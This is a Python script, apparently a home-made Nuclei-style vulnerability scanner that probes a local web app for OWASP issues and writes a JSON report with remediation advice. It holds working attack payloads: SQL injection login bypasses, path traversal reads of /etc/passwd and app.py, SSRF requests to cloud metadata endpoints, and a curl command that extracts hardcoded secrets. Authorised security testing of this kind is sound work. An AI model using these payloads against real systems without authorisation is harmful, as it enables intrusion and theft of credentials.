#!/usr/bin/env python3
"""
Custom Vulnerability Scanner - Nuclei-style output
Scans for OWASP Top 10 vulnerabilities
"""

import requests
import json
import sys
from datetime import datetime
from urllib.parse import quote

TARGET_URL = "http://127.0.0.1:8888"
RESULTS = []

def add_finding(name, severity, description, evidence, curl_command="", remediation=""):
    """Add a vulnerability finding"""
    RESULTS.append({
        "template-id": name.lower().replace(" ", "-"),
        "info": {
            "name": name,
            "severity": severity,
            "description": description,
            "remediation": remediation
        },
        "type": "http",
        "host": TARGET_URL,
        "matched-at": TARGET_URL,
        "extracted-results": evidence,
        "curl-command": curl_command,
        "timestamp": datetime.utcnow().isoformat() + "Z"
    })

def test_sql_injection():
    """Test for SQL Injection in /login endpoint"""
    print("[*] Testing SQL Injection...")

    payloads = [
        {"username": "admin' OR '1'='1", "password": "anything"},
        {"username": "admin'--", "password": "anything"},
        {"username": "' UNION SELECT 'pwned','pwned'--", "password": "x"}
    ]

    for payload in payloads:
        try:
            response = requests.post(
                f"{TARGET_URL}/login",
                json=payload,
                timeout=5
            )

            if response.status_code == 200 or "eyJ" in response.text:  # JWT token starts with eyJ
                add_finding(
                    name="SQL Injection - Authentication Bypass",
                    severity="critical",
                    description="The /login endpoint is vulnerable to SQL injection. Attacker can bypass authentication using SQL injection payloads in the username field.",
                    evidence=[
                        f"Payload: {payload}",
                        f"Status: {response.status_code}",
                        f"Response: {response.text[:200]}"
                    ],
                    curl_command=f"curl -X POST {TARGET_URL}/login -H 'Content-Type: application/json' -d '{json.dumps(payload)}'",
                    remediation="Use parameterized queries: cursor.execute('SELECT * FROM users WHERE name=? AND pass=?', (u, p))"
                )
                print(f"  [!] CRITICAL: SQL Injection found with payload: {payload['username']}")
                break
        except Exception as e:
            print(f"  [-] Error testing SQL injection: {e}")

def test_path_traversal():
    """Test for Path Traversal in /avatar endpoint"""
    print("[*] Testing Path Traversal...")

    payloads = [
        "../app.py",
        "../../etc/passwd",
        "../../../etc/passwd",
        "....//....//etc/passwd",
        "..%2f..%2fetc%2fpasswd"
    ]

    for payload in payloads:
        try:
            response = requests.get(
                f"{TARGET_URL}/avatar",
                params={"file": payload},
                timeout=5
            )

            if response.status_code == 200:
                content = response.text[:500]
                # Check for indicators of successful path traversal
                if "from flask import" in content or "root:" in content or "def " in content:
                    add_finding(
                        name="Path Traversal - Arbitrary File Read",
                        severity="critical",
                        description="The /avatar endpoint is vulnerable to path traversal. Attacker can read arbitrary files from the server filesystem.",
                        evidence=[
                            f"Payload: {payload}",
                            f"Status: {response.status_code}",
                            f"File content (first 200 chars): {content[:200]}"
                        ],
                        curl_command=f"curl '{TARGET_URL}/avatar?file={quote(payload)}'",
                        remediation="Use secure_filename() and validate file path: if not os.path.abspath(filepath).startswith(os.path.abspath('static')): abort(403)"
                    )
                    print(f"  [!] CRITICAL: Path Traversal found with payload: {payload}")
                    break
        except Exception as e:
            print(f"  [-] Error testing path traversal: {e}")

def test_ssrf():
    """Test for SSRF in /webhook endpoint"""
    print("[*] Testing SSRF...")

    payloads = [
        {"url": "http://127.0.0.1:8888/"},
        {"url": "http://localhost:8888/"},
        {"url": "http://169.254.169.254/latest/meta-data/"},  # AWS metadata
        {"url": "http://metadata.google.internal/computeMetadata/v1/"},  # GCP metadata
    ]

    for payload in payloads:
        try:
            response = requests.post(
                f"{TARGET_URL}/webhook",
                json=payload,
                timeout=5
            )

            if response.status_code == 200 and len(response.text) > 0:
                add_finding(
                    name="Server-Side Request Forgery (SSRF)",
                    severity="critical",
                    description="The /webhook endpoint is vulnerable to SSRF. Attacker can make the server send requests to arbitrary URLs including internal network resources and cloud metadata services.",
                    evidence=[
                        f"Payload: {payload}",
                        f"Status: {response.status_code}",
                        f"Response length: {len(response.text)} bytes",
                        f"Response preview: {response.text[:200]}"
                    ],
                    curl_command=f"curl -X POST {TARGET_URL}/webhook -H 'Content-Type: application/json' -d '{json.dumps(payload)}'",
                    remediation="Implement URL allowlist and block internal IPs: ALLOWED_HOSTS = ['api.trusted.com']; if parsed.hostname not in ALLOWED_HOSTS: abort(403)"
                )
                print(f"  [!] CRITICAL: SSRF found with URL: {payload['url']}")
                break
        except Exception as e:
            print(f"  [-] Error testing SSRF: {e}")

def test_hardcoded_secrets():
    """Test for exposed secrets via path traversal"""
    print("[*] Testing for Hardcoded Secrets exposure...")

    try:
        response = requests.get(
            f"{TARGET_URL}/avatar",
            params={"file": "../app.py"},
            timeout=5
        )

        if response.status_code == 200 and "SECRET=" in response.text:
            secrets_found = []
            for line in response.text.split('\n'):
                if 'SECRET' in line or 'PASSWORD' in line or 'API_KEY' in line:
                    secrets_found.append(line.strip())

            add_finding(
                name="Exposed Hardcoded Secrets",
                severity="critical",
                description="Application source code containing hardcoded secrets is accessible via path traversal vulnerability. JWT secret key is hardcoded in source code.",
                evidence=[
                    "Secrets found in source code:",
                    *secrets_found
                ],
                curl_command=f"curl '{TARGET_URL}/avatar?file=../app.py' | grep -i secret",
                remediation="Move secrets to environment variables: SECRET = os.environ.get('JWT_SECRET_KEY')"
            )
            print(f"  [!] CRITICAL: Hardcoded secrets exposed in source code")
    except Exception as e:
        print(f"  [-] Error testing hardcoded secrets: {e}")

def test_missing_authentication():
    """Test for endpoints without authentication"""
    print("[*] Testing for Missing Authentication...")

    endpoints = ["/avatar?file=test.png", "/webhook"]

    for endpoint in endpoints:
        try:
            if "/avatar" in endpoint:
                response = requests.get(f"{TARGET_URL}{endpoint}", timeout=5)
            else:
                response = requests.post(
                    f"{TARGET_URL}{endpoint}",
                    json={"url": "http://example.com"},
                    timeout=5
                )

            # Endpoints should require authentication
            if response.status_code != 401 and response.status_code != 403:
                add_finding(
                    name="Missing Authentication",
                    severity="high",
                    description=f"Endpoint {endpoint} is accessible without authentication, allowing unauthorized access to sensitive functionality.",
                    evidence=[
                        f"Endpoint: {endpoint}",
                        f"Status: {response.status_code}",
                        "No authentication required"
                    ],
                    curl_command=f"curl '{TARGET_URL}{endpoint}'",
                    remediation="Implement authentication decorator: @require_auth or use Flask-Login"
                )
                print(f"  [!] HIGH: Missing authentication on {endpoint}")
        except Exception as e:
            print(f"  [-] Error testing authentication: {e}")

def test_information_disclosure():
    """Test for information disclosure"""
    print("[*] Testing for Information Disclosure...")

    try:
        # Test for verbose error messages
        response = requests.post(
            f"{TARGET_URL}/login",
            json={},  # Missing required fields
            timeout=5
        )

        if response.status_code == 500 or "Traceback" in response.text or "Error" in response.text:
            add_finding(
                name="Information Disclosure - Verbose Errors",
                severity="medium",
                description="Application returns verbose error messages that may reveal internal implementation details.",
                evidence=[
                    f"Status: {response.status_code}",
                    f"Response: {response.text[:300]}"
                ],
                curl_command=f"curl -X POST {TARGET_URL}/login -H 'Content-Type: application/json' -d '{{}}'",
                remediation="Implement custom error handlers: @app.errorhandler(500); Use DEBUG=False in production"
            )
            print(f"  [!] MEDIUM: Information disclosure via verbose errors")
    except Exception as e:
        print(f"  [-] Error testing information disclosure: {e}")

def generate_report():
    """Generate JSON report in nuclei format"""
    print(f"\n[+] Scan complete. Found {len(RESULTS)} vulnerabilities.\n")

    # Summary
    critical = sum(1 for r in RESULTS if r['info']['severity'] == 'critical')
    high = sum(1 for r in RESULTS if r['info']['severity'] == 'high')
    medium = sum(1 for r in RESULTS if r['info']['severity'] == 'medium')

    print("=" * 70)
    print("VULNERABILITY SUMMARY")
    print("=" * 70)
    print(f"🔴 Critical: {critical}")
    print(f"🟠 High:     {high}")
    print(f"🟡 Medium:   {medium}")
    print("=" * 70)

    return json.dumps(RESULTS, indent=2)

def main():
    print("=" * 70)
    print("VULNERABILITY SCANNER - Nuclei-style")
    print("=" * 70)
    print(f"Target: {TARGET_URL}")
    print(f"Started: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}")
    print("=" * 70 + "\n")

    # Run tests
    test_sql_injection()
    test_path_traversal()
    test_ssrf()
    test_hardcoded_secrets()
    test_missing_authentication()
    test_information_disclosure()

    # Generate report
    report = generate_report()

    # Save to file
    with open('scan_results.json', 'w') as f:
        f.write(report)

    print(f"\n[+] Report saved to: scan_results.json")
    print(f"[+] View report: cat scan_results.json\n")

    return report

if __name__ == "__main__":
    try:
        report = main()
        print(report)
    except KeyboardInterrupt:
        print("\n[!] Scan interrupted by user")
        sys.exit(1)
    except Exception as e:
        print(f"[!] Error: {e}")
        sys.exit(1)
